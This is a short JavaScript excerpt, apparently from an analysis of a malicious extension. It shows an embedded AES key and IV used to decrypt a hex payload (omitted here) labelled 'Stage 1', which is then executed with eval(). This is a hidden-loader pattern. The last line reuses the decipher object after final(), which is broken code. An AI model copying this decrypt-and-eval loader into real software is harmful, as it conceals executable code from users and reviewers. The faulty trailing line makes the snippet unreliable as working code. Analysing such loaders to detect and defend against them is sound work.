const crypto = require("crypto");

// AES parameters embedded in the extension
let d = crypto.createDecipheriv(
  "aes-256-cbc",
  "wDO6YyTm6DL0T0zJ0SXhUql5Mo0pdlSz",                    // 32-byte key
  Buffer.from("dfc1fefb224b2a757b7d3d97a93a1db9", "hex") // 16-byte IV
);

// Encrypted payload is a long hex string (truncated here)
let b = d.update(
  "d4f0f5c6b7c5...<hex omitted>...9f2a",
  "hex",
  "utf8"
);

b += d.final("utf8");

// Executes the decrypted Stage 1 code
eval(b);

const extra = d.update("0123456789abcdef0123456789abcdef", "hex", "utf8");
